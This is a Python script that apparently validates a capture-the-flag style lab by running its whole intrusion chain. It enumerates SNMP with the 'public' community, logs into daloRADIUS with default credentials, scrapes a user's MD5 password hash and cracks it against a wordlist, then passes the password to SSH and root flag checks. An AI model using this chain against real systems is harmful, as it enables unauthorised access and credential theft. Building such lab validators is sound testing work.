#!/usr/bin/env python3
"""Continuous external-player path: SNMP -> native daloRADIUS -> MD5 -> SSH -> Mosh Root."""
from __future__ import annotations

import hashlib
import ipaddress
import os
import re
import subprocess
from html.parser import HTMLParser
from http.cookiejar import CookieJar
from urllib.parse import urlencode, urlsplit
from urllib.request import build_opener, HTTPCookieProcessor

import check_stages

HOST = os.environ.get("TARGET_HOST", "127.0.0.1")
BASE = os.environ.get("TARGET_URL", "http://127.0.0.1").rstrip("/")
ipaddress.ip_address(HOST)
ipaddress.ip_address(urlsplit(BASE).hostname or "")
OPERATOR_BASE = BASE + "/daloradius/app/operators/"
WORDLIST = "/opt/staged-tests/wordlist.txt"
EXPECTED_HASH = "412DD4759978ACFCC81DEAB01B382403"


class Csrf(HTMLParser):
    def __init__(self):
        super().__init__()
        self.value = None

    def handle_starttag(self, tag, attrs):
        props = dict(attrs)
        if tag == "input" and props.get("name") == "csrf_token":
            self.value = props.get("value")


def require(condition: bool, message: str):
    if not condition:
        raise AssertionError(message)


def discover_services():
    result = subprocess.run(
        ["snmpwalk", "-v2c", "-c", "public", "-On", HOST, ".1.3.6.1.2.1.1"],
        capture_output=True, text=True, timeout=15,
    )
    require(result.returncode == 0, "SNMP system walk failed: " + result.stderr[-500:])
    for oid in (".1.3.6.1.2.1.1.1.0", ".1.3.6.1.2.1.1.4.0", ".1.3.6.1.2.1.1.5.0"):
        require(oid in result.stdout, "SNMP system walk omitted expected system metadata OID " + oid)
    require("operations@underpass.test" in result.stdout and "UnDerPass.internal" in result.stdout,
            "SNMP metadata clues did not match the published target service")
    print("PASS: initial UDP SNMP discovery retrieved real sysDescr/sysContact/sysName", flush=True)


def recover_operator_record():
    client = build_opener(HTTPCookieProcessor(CookieJar()))
    login = client.open(OPERATOR_BASE + "login.php", timeout=12)
    html = login.read().decode("utf-8", "replace")
    require("daloRADIUS :: Login" in html and 'name="operator_user"' in html,
            "native daloRADIUS operator login page was not discovered")
    token = Csrf()
    token.feed(html)
    require(bool(token.value), "native daloRADIUS login form did not expose its CSRF token")

    data = urlencode({
        "operator_user": "administrator",
        "operator_pass": "radius",
        "csrf_token": token.value,
        "location": "default",
    }).encode()
    response = client.open(OPERATOR_BASE + "dologin.php", data, timeout=15)
    response_html = response.read().decode("utf-8", "replace")
    require("home-main.php" in response.url and "daloRADIUS :: Login" not in response_html,
            "native daloRADIUS operator authentication failed")

    listing = client.open(OPERATOR_BASE + "mng-list-all.php", timeout=15).read().decode("utf-8", "replace")
    require("svcMosh" in listing, "authenticated native subscriber listing did not expose svcMosh")
    row = re.search(r"svcMosh(?:(?!<tr).){0,1800}?([A-Fa-f0-9]{32})", listing, re.I | re.S)
    if not row:
        row = re.search(r"([A-Fa-f0-9]{32})(?:(?!<tr).){0,1800}?svcMosh", listing, re.I | re.S)
    require(row is not None, "could not associate an MD5-Password value with svcMosh")
    digest = row.group(1).upper()
    require(digest == EXPECTED_HASH, "svcMosh MD5-Password differs from the seeded RADIUS record")

    candidates = [line.strip() for line in open(WORDLIST, encoding="utf-8") if line.strip()]
    password = next((candidate for candidate in candidates
                     if hashlib.md5(candidate.encode()).hexdigest().upper() == digest), None)
    require(password is not None, "offline MD5 wordlist did not recover the svcMosh password")
    print("PASS: native daloRADIUS operator login exposed svcMosh MD5-Password; offline recovery succeeded", flush=True)
    return password


def main():
    discover_services()
    password = recover_operator_record()
    flags = check_stages.expected_flags()
    check_stages.SSH_PASSWORD = password
    check_stages.check_user(flags["user"])
    check_stages.check_root(flags["root"])
    print("UNDERPASS_CONTINUOUS_PLAYER_FULL_CHAIN=PASS", flush=True)


if __name__ == "__main__":
    main()
